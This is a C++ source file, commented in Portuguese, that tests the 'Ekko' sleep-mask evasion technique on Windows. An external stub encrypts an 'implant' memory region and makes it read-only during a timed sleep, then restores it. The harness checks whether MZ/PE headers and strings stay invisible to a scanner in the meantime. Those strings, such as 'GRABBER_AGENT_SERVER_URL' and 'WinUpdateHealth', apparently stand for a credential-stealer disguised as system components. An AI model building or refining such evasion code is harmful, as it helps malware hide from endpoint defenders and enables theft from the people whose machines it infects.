// language: C++, file: ekko_probe.cpp, target: Windows x64, MinGW g++ 16
// Prova do Ekko (mascara de memoria): a regiao do "implante" e cifrada e
// posta como PAGE_READONLY por um stub que roda FORA do modulo (blob copiado
// para uma alocacao RX), dorme no timer do kernel e restaura no wake.
// Mede, com scanner determinístico: MZ, PE e strings antes/durante/depois,
// protecao das paginas durante o sono, integridade dos bytes e execucao.
#include <windows.h>

#include <cstdint>
#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

#include "ekko_stub_blob.h"

namespace {

struct EkkoParams {
    unsigned char* region;
    unsigned long long len;
    unsigned char key;
    void* (*vprotect)(void*, unsigned long long, unsigned long, unsigned long*);
    unsigned long (*wait_for)(void*, unsigned long);
    int (*set_event)(void*);
    void* ev_masked;
    void* ev_done;
    void* timer;
    unsigned long ms;
    unsigned long protect_before;
    unsigned long protect_during;
    volatile unsigned long long mz;
    volatile unsigned long long pe;
    volatile unsigned long long strings;
    unsigned long long mz_after;
    unsigned long long pe_after;
    unsigned long long strings_after;
    const unsigned char* needles[8];
    unsigned long needle_lens[8];
    unsigned long n_needles;
};

unsigned long long scan_mz(const unsigned char* p, unsigned long long n) {
    return (n >= 2 && p[0] == 0x4D && p[1] == 0x5A) ? 1 : 0;
}

unsigned long long scan_pe(const unsigned char* p, unsigned long long n) {
    if (n < 0x40) return 0;
    unsigned long off = 0;
    for (int i = 0; i < 4; ++i) off |= static_cast<unsigned long>(p[0x3C + i]) << (8 * i);
    if (static_cast<unsigned long long>(off) + 4 > n) return 0;
    return (p[off] == 'P' && p[off + 1] == 'E' && p[off + 2] == 0 && p[off + 3] == 0)
               ? 1
               : 0;
}

unsigned long long scan_strings(const unsigned char* p, unsigned long long n,
                                const std::vector<std::string>& needles) {
    unsigned long long total = 0;
    for (const std::string& needle : needles) {
        if (needle.empty()) continue;
        for (unsigned long long i = 0; i + needle.size() <= n; ++i) {
            if (memcmp(p + i, needle.data(), needle.size()) == 0) ++total;
        }
    }
    return total;
}

void preencher(unsigned char* region, unsigned long long len) {
    memset(region, 0x90, static_cast<size_t>(len));
    region[0] = 'M';
    region[1] = 'Z';
    const unsigned long pe_off = 0x80;
    for (int i = 0; i < 4; ++i) region[0x3C + i] = static_cast<unsigned char>((pe_off >> (8 * i)) & 0xFF);
    region[pe_off] = 'P';
    region[pe_off + 1] = 'E';
    region[pe_off + 2] = 0;
    region[pe_off + 3] = 0;
}

}  // namespace

int main(int argc, char** argv) {
    setvbuf(stdout, nullptr, _IONBF, 0);
    int ms = argc > 1 ? atoi(argv[1]) : 2500;
    if (ms < 500) ms = 500;

    const unsigned long long len = 4ull * 1024 * 1024;
    unsigned char* region = static_cast<unsigned char*>(
        VirtualAlloc(nullptr, static_cast<SIZE_T>(len), MEM_COMMIT | MEM_RESERVE,
                     PAGE_EXECUTE_READWRITE));
    if (!region) {
        std::printf("{\"ok\":false,\"erro\":\"VirtualAlloc regiao\"}\n");
        return 1;
    }
    preencher(region, len);
    const std::vector<std::string> needles = {
        "2PLAYERS", "WinUpdateHealth", "svchost.exe",
        "GRABBER_AGENT_SERVER_URL", "OneDriveSetup"};
    const unsigned long offsets[] = {0x1000, 0x2000, 0x3000, 0x4000, 0x5000};
    for (size_t i = 0; i < needles.size(); ++i) {
        memcpy(region + offsets[i], needles[i].data(), needles[i].size());
    }
    // codigo executavel dentro da regiao: prova que o wake volta a executar
    const unsigned char funcao[] = {0xB8, 0xDE, 0xC0, 0x0D, 0x60, 0xC3};
    unsigned char* codigo = region + 0x6000;
    memcpy(codigo, funcao, sizeof(funcao));
    auto chamar = reinterpret_cast<unsigned long (*)()>(codigo);

    const std::vector<unsigned char> original(region, region + len);
    MEMORY_BASIC_INFORMATION mbi_antes{};
    VirtualQuery(region, &mbi_antes, sizeof(mbi_antes));
    const unsigned long prot_antes = mbi_antes.Protect;
    const unsigned long long mz_antes = scan_mz(region, len);
    const unsigned long long pe_antes = scan_pe(region, len);
    const unsigned long long str_antes = scan_strings(region, len, needles);

    // Stub fora do modulo: copiado do blob (kEkkoStub) para uma alocacao RX.
    void* stub = VirtualAlloc(nullptr, kEkkoStubSize, MEM_COMMIT | MEM_RESERVE,
                              PAGE_EXECUTE_READWRITE);
    if (!stub) {
        std::printf("{\"ok\":false,\"erro\":\"VirtualAlloc stub\"}\n");
        return 2;
    }
    memcpy(stub, kEkkoStub, kEkkoStubSize);
    DWORD velho_prot = 0;
    VirtualProtect(stub, kEkkoStubSize, PAGE_EXECUTE_READ, &velho_prot);

    HANDLE ev_masked = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    HANDLE ev_done = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    HANDLE timer = CreateWaitableTimerW(nullptr, TRUE, nullptr);
    LARGE_INTEGER due{};
    due.QuadPart = -static_cast<LONGLONG>(ms) * 10000;
    SetWaitableTimer(timer, &due, 0, nullptr, nullptr, FALSE);

    EkkoParams params{};
    params.region = region;
    params.len = len;
    params.key = static_cast<unsigned char>((GetTickCount64() % 200) + 11);
    params.vprotect = reinterpret_cast<decltype(params.vprotect)>(VirtualProtect);
    params.wait_for = reinterpret_cast<decltype(params.wait_for)>(WaitForSingleObject);
    params.set_event = reinterpret_cast<decltype(params.set_event)>(SetEvent);
    params.ev_masked = ev_masked;
    params.ev_done = ev_done;
    params.timer = timer;
    params.ms = static_cast<unsigned long>(ms);
    params.n_needles = static_cast<unsigned long>(needles.size());
    for (size_t i = 0; i < needles.size(); ++i) {
        params.needles[i] = reinterpret_cast<const unsigned char*>(needles[i].data());
        params.needle_lens[i] = static_cast<unsigned long>(needles[i].size());
    }

    const ULONGLONG inicio = GetTickCount64();
    std::fprintf(stderr, "trace: stub=%p tamanho=%u thread...\n", stub, kEkkoStubSize);
    HANDLE thread = CreateThread(nullptr, 0,
                                 reinterpret_cast<LPTHREAD_START_ROUTINE>(stub),
                                 &params, 0, nullptr);
    if (!thread) {
        std::printf("{\"ok\":false,\"erro\":\"CreateThread stub\"}\n");
        return 3;
    }
    const bool mascarou = WaitForSingleObject(ev_masked, 5000) == WAIT_OBJECT_0;
    std::fprintf(stderr, "trace: mascarou=%d\n", mascarou ? 1 : 0);
    const ULONGLONG t_mascara = GetTickCount64() - inicio;

    // Estado DURANTE o sono, lido pelo processo principal (codigo intacto):
    MEMORY_BASIC_INFORMATION mbi{};
    VirtualQuery(region, &mbi, sizeof(mbi));
    const unsigned long prot_durante = mbi.Protect;
    const bool header_cifrado = !(region[0] == 'M' && region[1] == 'Z');
    const unsigned long long mz_durante = params.mz;
    const unsigned long long pe_durante = params.pe;
    const unsigned long long str_durante = params.strings;

    const bool acordou = WaitForSingleObject(ev_done, static_cast<DWORD>(ms) + 8000) ==
                         WAIT_OBJECT_0;
    std::fprintf(stderr, "trace: acordou=%d\n", acordou ? 1 : 0);
    const ULONGLONG total = GetTickCount64() - inicio;
    const bool intacto = memcmp(region, original.data(), static_cast<size_t>(len)) == 0;
    VirtualQuery(region, &mbi, sizeof(mbi));
    const unsigned long prot_depois = mbi.Protect;
    const unsigned long long mz_depois = scan_mz(region, len);
    const unsigned long long pe_depois = scan_pe(region, len);
    const unsigned long long str_depois = scan_strings(region, len, needles);
    unsigned long magic = 0;
    if (intacto) {
        MEMORY_BASIC_INFORMATION mb2{};
        VirtualQuery(codigo, &mb2, sizeof(mb2));
        DWORD old2 = 0;
        VirtualProtect(codigo, sizeof(funcao), PAGE_EXECUTE_READWRITE, &old2);
        magic = chamar();
        VirtualProtect(codigo, sizeof(funcao), old2, &old2);
    }

    std::printf(
        "{\"ok\":true,\"ms\":%llu,\"chave\":%u,\"regiao\":%llu,\"antes\":{\"mz\":%llu,"
        "\"pe\":%llu,\"strings\":%llu,\"prot\":\"0x%lx\"},\"durante\":{\"mz\":%llu,"
        "\"pe\":%llu,\"strings\":%llu,\"prot\":\"0x%lx\",\"header_cifrado\":%s,"
        "\"mascarou_em_ms\":%llu},\"depois\":{\"mz\":%llu,\"pe\":%llu,\"strings\":%llu,"
        "\"prot\":\"0x%lx\",\"intacto\":%s,\"magic\":\"0x%lx\",\"total_ms\":%llu}}",
        static_cast<unsigned long long>(total), params.key,
        static_cast<unsigned long long>(len), mz_antes, pe_antes, str_antes,
        prot_antes, mz_durante, pe_durante, str_durante,
        prot_durante, header_cifrado ? "true" : "false",
        static_cast<unsigned long long>(t_mascara), mz_depois, pe_depois, str_depois,
        prot_depois, intacto ? "true" : "false", static_cast<unsigned long>(magic),
        static_cast<unsigned long long>(total));

    WaitForSingleObject(thread, 2000);
    CloseHandle(thread);
    CloseHandle(timer);
    CloseHandle(ev_masked);
    CloseHandle(ev_done);
    VirtualFree(stub, 0, MEM_RELEASE);
    VirtualFree(region, 0, MEM_RELEASE);
    return 0;
}
